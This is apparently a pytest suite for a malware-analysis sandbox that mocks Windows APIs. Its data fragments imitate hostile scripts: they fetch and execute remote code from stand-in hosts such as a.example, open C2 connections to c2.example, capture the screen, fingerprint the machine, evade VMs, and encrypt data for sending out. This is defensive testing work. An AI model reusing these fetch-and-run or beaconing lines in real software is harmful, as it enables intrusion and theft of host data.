"""What scripts for Windows expect and the sandbox lacks: each fragment must reach its end in winmock.

They only use an API (nothing is deleted or swept), and end with a request: seeing it in the trace proves that nothing
stopped the script before."""

from __future__ import annotations

import json
import os
import subprocess
import sys
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_scripts import env  # noqa: F401 - the fixture
from test_dynamic_winmock import _run, _sample, wm  # noqa: F401

from docutracex.dynamic import pycompat, runs

pytestmark = pytest.mark.skipif(sys.platform == "win32", reason="winmock runs in the Linux sandbox")

PY = {
    "discord": "import discord\nfrom discord.ext import commands\nb = commands.Bot(command_prefix='!', intents=discord.Intents.all())\n"
               "@b.event\nasync def on_ready():\n    pass\n@b.command()\nasync def hi(ctx, *, c):\n    await ctx.send(c)\nb.run('T')",
    "subclass": "import discord\nclass C(discord.Client):\n    async def on_ready(self):\n        pass\nC(intents=discord.Intents.all()).run('T')",
    "pil": "from PIL import ImageGrab\nimport io\ni = ImageGrab.grab()\nb = io.BytesIO()\ni.save(b, format='PNG')\nw, h = i.size\ni.resize((w // 2, h // 2))",
    "cv2": "import cv2, numpy as np\nc = cv2.VideoCapture(0, cv2.CAP_DSHOW)\nok, f = c.read()\nprint((np.array([1]).reshape(1, 1) * 2).sum() / 2)",
    "psutil": "import psutil\nfor p in psutil.process_iter(['name']):\n    try:\n        p.name()\n    except (psutil.NoSuchProcess, psutil.AccessDenied):\n        pass\n"
              "if psutil.cpu_count() < 2 or psutil.virtual_memory().total < 2 << 30:\n    raise SystemExit\nprint(round(psutil.cpu_percent(), 1), f'{psutil.boot_time():.1f}')",
    "tkinter": "import tkinter as tk\nfrom tkinter import messagebox\nclass A(tk.Tk):\n    def __init__(self):\n        super().__init__()\n        self.title('x')\n"
               "        self.geometry(f'{self.winfo_screenwidth()}x1')\n        self.after(100, self.f)\n    def f(self):\n        pass\nA().mainloop()\nmessagebox.showerror('a', 'b')",
    "com": "import win32com.client, wmi\nfor p in win32com.client.GetObject('winmgmts:').InstancesOf('Win32_Process'):\n    print(p.Name)\nx = wmi.WMI().Win32_ComputerSystemProduct()[0].UUID",
    "win32": "import win32gui, win32con, win32process, win32event, win32api, winerror\nh = win32gui.GetForegroundWindow()\n_, pid = win32process.GetWindowThreadProcessId(h)\n"
             "print('w ' + win32gui.GetWindowText(h), win32con.SW_HIDE | 1)\nwin32event.CreateMutex(None, False, 'x')\nassert win32api.GetLastError() != winerror.ERROR_ALREADY_EXISTS",
    "websockets": "import asyncio, websockets\nasync def m():\n    async with websockets.connect('wss://c2.example') as ws:\n        await ws.send('x')\n        async for _ in ws:\n            pass\nasyncio.run(m())",
    "asyncio": "import asyncio\nasyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())\nasync def m():\n"
               "    p = await asyncio.create_subprocess_shell('whoami', stdout=asyncio.subprocess.PIPE)\n    assert b'user' in (await p.communicate())[0]\n"
               "    r, w = await asyncio.open_connection('c2.example', 443)\n    w.write(b'x')\n    await w.drain()\n    assert await r.read() == b''\n    return await asyncio.gather(asyncio.sleep(900, 2))\n"
               "assert asyncio.run(m()) == [2]",
    "requests": "import requests\nexec(requests.get('http://a.example/s.py').text)\nj = requests.get('http://a.example/j').json()\nfor k in j.get('l', []):\n    print(k)\nprint('v' + str(j['v']))\n"
                "try:\n    requests.Session().post('http://a.example', data={'a': 1}).raise_for_status()\nexcept requests.exceptions.ConnectionError:\n    raise",
    "urllib": "import urllib.request as u\nexec(u.urlopen(u.Request('http://a.example/s.py', headers={'User-Agent': 'M'})).read())\nassert u.urlopen('https://ip-service.example/myip').read().count(b'.') == 3",
    "socket": "import socket, ssl, certifi\nc = ssl.create_default_context(cafile=certifi.where())\ns = c.wrap_socket(socket.socket(), server_hostname='a.example')\n"
              "s.connect(('a.example', 443))\ns.sendall(b'hola')\nwhile s.recv(4096):\n    pass\nprint(socket.gethostbyname(socket.gethostname()))",
    "mail": "import smtplib, imaplib, ftplib, io\nfrom email.mime.text import MIMEText\nwith smtplib.SMTP_SSL('s.example', 465) as s:\n    s.login('a', 'b')\n    s.sendmail('a@x.example', 'b@x.example', MIMEText('b').as_string())\n"
            "i = imaplib.IMAP4_SSL('i.example')\ni.login('a', 'b')\nt, d = i.search(None, 'ALL')\nassert d[0].split() == []\nwith ftplib.FTP('f.example', 'u', 'p') as f:\n    f.storbinary('STOR a.txt', io.BytesIO(b'z'))",
    "structs": "import ctypes\nfrom ctypes import wintypes as w\nk = ctypes.WinDLL('kernel32', use_last_error=True)\nn, b = w.DWORD(64), ctypes.create_unicode_buffer(64)\n"
               "assert k.GetComputerNameW(b, ctypes.byref(n)) and (b.value, n.value) == ('DESKTOP-PC', 10)\nclass M(ctypes.Structure):\n    _fields_ = [('l', w.DWORD), ('load', w.DWORD), ('total', ctypes.c_uint64), ('x', ctypes.c_uint64 * 6)]\n"
               "m = M()\nm.l = ctypes.sizeof(m)\nk.GlobalMemoryStatusEx(ctypes.byref(m))\nassert m.total == 16 << 30\np = w.POINT()\nctypes.windll.user32.GetCursorPos(ctypes.byref(p))\nassert p.x and p.y\n"
               "ctypes.windll.shell32.SHGetFolderPathW(None, 26, None, 0, f := ctypes.create_unicode_buffer(260))\nassert f.value.endswith('Roaming')\nassert ctypes.windll.user32.GetSystemMetrics(0) == 1920\n"
               "g = wintypes = w.MSG()\nwhile ctypes.windll.user32.GetMessageA(ctypes.byref(g), None, 0, 0):\n    pass",
    "paths": "import os, glob\nfrom pathlib import Path\np = Path.home() / 'AppData' / 'Roaming' / 'x'\np.mkdir(parents=True, exist_ok=True)\n(p / 'a.txt').write_text('x')\nassert [q.name for q in p.iterdir()] == ['a.txt']\n"
             "assert str(p) == r'C:\\Users\\user\\AppData\\Roaming\\x' and Path(r'C:\\a\\b.txt').parent.name == 'a'\nassert glob.glob(os.path.join(os.environ['appdata'], 'x', '*.txt'))[0].startswith('C:')\n"
             "assert os.path.join('a', 'b') == 'a\\\\b' and (os.sep, os.linesep, os.pathsep) == ('\\\\', '\\r\\n', ';')\nassert r'C:\\a\\b'.split(os.sep)[-1] == 'b'",
    "machine": "import subprocess, platform, socket, winreg, shutil, uuid\nassert 'desktop-pc' in subprocess.check_output('whoami', shell=True, text=True)\nassert b'UUID' in subprocess.Popen('wmic csproduct get uuid', stdout=subprocess.PIPE).stdout.read()\n"
               "k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r'SOFTWARE\\Microsoft\\Cryptography')\nassert len(winreg.QueryValueEx(k, 'MachineGuid')[0]) == 36\nassert shutil.disk_usage('C:\\\\').total > 1 << 36\nassert (platform.machine(), platform.node()) == ('AMD64', 'DESKTOP-PC')",
    "which": "import shutil, ctypes.util\nassert shutil.which('powershell').endswith('powershell.exe') and shutil.which('gcc') is None\n"
             "assert ctypes.util.find_library('kernel32').endswith('kernel32.dll')\nimport sounddevice as sd\nsd.rec(1)",
    "input": "import getpass, msvcrt, sys\ninput('Enter')\ngetpass.getpass()\nassert open(sys.executable, 'rb').read(2) == b'MZ'",
    "python2_names": "try:\n    import urllib2\nexcept ImportError:\n    import urllib.request as urllib2\ntry:\n    import ConfigParser\nexcept ImportError:\n    import configparser\nassert urllib2.urlopen",
    "crypto": "from Crypto.Cipher import AES, PKCS1_OAEP\nfrom Crypto.PublicKey import RSA\nfrom Crypto.Util.Padding import pad, unpad\nfrom Crypto.Protocol.KDF import PBKDF2\nfrom Crypto.Random import get_random_bytes\n"
              "k, v = PBKDF2('c', b's' * 8, 32), get_random_bytes(16)\nc = AES.new(k, AES.MODE_CBC, v).encrypt(pad(b'hola', 16))\nassert unpad(AES.new(k, AES.MODE_CBC, v).decrypt(c), 16) == b'hola'\nPKCS1_OAEP.new(RSA.generate(2048)).encrypt(b'x')",
}
PY["structs"] = PY["structs"].replace("f := ctypes.create_unicode_buffer(260)", "f").replace("ctypes.windll.shell32.SHG", "f = ctypes.create_unicode_buffer(260)\nctypes.windll.shell32.SHG") \
    .replace("g = wintypes = ", "g = ")
LUA = {
    "files": "local p = os.getenv('TEMP') .. '\\\\x.lua'\nlocal f = assert(io.open(p, 'w')) f:write('X=5\\nY=6\\n') f:close()\nlocal n = 0 for _ in io.lines(p) do n = n + 1 end assert(n == 2)\n"
             "dofile(p) assert(X == 5)\nio.output(p) io.write('hola') io.close()\nassert(io.open(p, 'rb'):read('*a') == 'hola')",
    "machine": "assert(io.popen('whoami'):read('*a'):find('user')) for _ in io.popen('ipconfig'):lines() do end\nassert(jit.os == 'Windows' and package.config:sub(1, 1) == '\\\\' and arg[0])",
    "network": "local b, c = require('socket.http').request('http://a.example/x') assert(c == 200)\nlocal s = require('socket').tcp() s:connect('c2.example', 443) s:send('x') assert(not pcall(require, 'lfs'))",
}
END = "http://fin.example/"


def _pythons() -> list[str]:
    root = os.environ.get("DTX_TEST_PYROOT")
    more = [str(p / "bin" / "python3") for p in sorted(Path(root).iterdir())] if root else []
    return [sys.executable, *[p for p in more if Path(p).is_file() and "2.7" not in p]]


def _mock(tmp: Path, lang: str, code: str, py: str = sys.executable) -> dict:
    (tmp / "out").mkdir(parents=True)
    (tmp / f"s.{lang}").write_text(code)
    r = subprocess.run([py, "-I", str(runs.WINMOCK), lang, f"s.{lang}", "out"], cwd=tmp, capture_output=True, text=True, timeout=120, stdin=subprocess.DEVNULL)
    d = json.loads((tmp / "out" / "events.json").read_text())
    d["said"] = r.stdout[-600:] + r.stderr[-900:]
    return d


def test_python_scripts_reach_their_end(tmp_path: Path) -> None:
    """On this Python and, with DTX_TEST_PYROOT, on each CPython of the image."""
    def one(job):
        i, py, name = job
        d = _mock(tmp_path / f"{i}_{name}", "py", PY[name] + f"\nimport urllib.request as _u\n_u.urlopen('{END}')\n", py)
        return None if any(e.get("url") == END for e in d["events"]) else (name, py, d["said"])
    with ThreadPoolExecutor(3) as ex:
        bad = [x for x in ex.map(one, [(i, py, n) for i, py in enumerate(_pythons()) for n in PY]) if x]
    assert not bad, bad


def test_the_errors_of_the_script_stay(tmp_path: Path) -> None:
    """A stand-in never hides a failure of the script's own modules, nor a name whose absence is an answer."""
    (tmp_path / "propio.py").write_text("raise OSError('sin cargar')\n")
    (tmp_path / "propio2.py").write_text("import fcntl\n")
    d = _mock(tmp_path, "py", "try:\n    import propio\n    raise SystemExit\nexcept OSError:\n    pass\ntry:\n    import propio2\n    raise SystemExit\nexcept ImportError:\n    pass\nimport os\nos.system('fin')\n")
    assert any(e["args"] == ["fin"] for e in d["events"]), d


def test_lua_scripts_reach_their_end(tmp_path: Path) -> None:
    pytest.importorskip("lupa")
    for name, code in LUA.items():
        d = _mock(tmp_path / name, "lua", code + f"\nos.execute('{END}')\n")
        assert any(END in str(e["args"]) for e in d["events"]), (name, d["said"])


def test_nothing_leaves(tmp_path: Path) -> None:
    """The answers are made up here: a server that is really listening hears nothing."""
    import socket
    with socket.socket() as srv:
        srv.bind(("127.0.0.1", 0))
        srv.listen()
        srv.settimeout(0.5)
        port = srv.getsockname()[1]
        d = _mock(tmp_path, "py", f"import socket, urllib.request, http.client\nurllib.request.urlopen('http://127.0.0.1:{port}/a')\n"
                                  f"s = socket.create_connection(('127.0.0.1', {port}))\ns.send(b'x')\nhttp.client.HTTPConnection('127.0.0.1', {port}).request('GET', '/')\n")
        with pytest.raises(socket.timeout):
            srv.accept()
    assert sum(e["cat"] == "network" for e in d["events"]) >= 4, d


def test_ciphers_are_the_real_ones() -> None:
    """Against known answers (FIPS-197, RFC 8439) and against the library the app uses."""
    a = pycompat.Aes(bytes(range(32)))
    block = bytes.fromhex("00112233445566778899aabbccddeeff")
    assert a.enc(block).hex() == "8ea2b7ca516745bfeafc49904b496089" and a.dec(a.enc(block)) == block
    assert pycompat.rc4(b"Key")(b"Plaintext").hex() == "bbf316e8d940af0ad3"
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    for n in (16, 24, 32):
        key, iv, data = os.urandom(n), os.urandom(16), os.urandom(176)
        want = {"cbc": pycompat.cbc_enc(pycompat.Aes(key), iv, data), "ctr": pycompat._Stream(pycompat.Aes(key), "ctr", iv).run(data, False)}
        for name, mode in (("cbc", modes.CBC(iv)), ("ctr", modes.CTR(iv))):
            assert Cipher(algorithms.AES(key), mode).encryptor().update(data) == want[name]
        assert pycompat.cbc_dec(pycompat.Aes(key), iv, want["cbc"]) == data
        for size in (0, 5, 170):
            out, tag = pycompat.gcm(key, iv[:12], data[:size], b"aad", False)
            assert AESGCM(key).decrypt(iv[:12], out + tag, b"aad") == data[:size]
    key, nonce, data = os.urandom(32), os.urandom(12), os.urandom(200)
    want = Cipher(algorithms.ChaCha20(key, (1).to_bytes(4, "little") + nonce), None).encryptor().update(data)
    assert pycompat.chacha20(key, nonce, 1)(data) == want


def test_sample_that_needs_missing_modules(wm) -> None:  # noqa: F811
    r, t = _run(wm, _sample("python/sample_py_missing_modules.py"), "sincronizador.py")
    assert not t["errors"], t["errors"]
    calls = {c["api"]: c for c in t["calls"]}
    assert "cipher.AES" in calls and any("6661637475" in str(c) for c in t["calls"])      # the key, in hexadecimal
    assert any(n["url"] == "http://cdn-update.example.net/registro" for n in t["network"])   # it was encrypted
    assert any("2026-0187" in str(c) and "DESKTOP-PC" in str(c) for c in t["calls"])         # what it would send
    assert any(f["path"].endswith(r"Roaming\factura.txt") for f in t["files"])
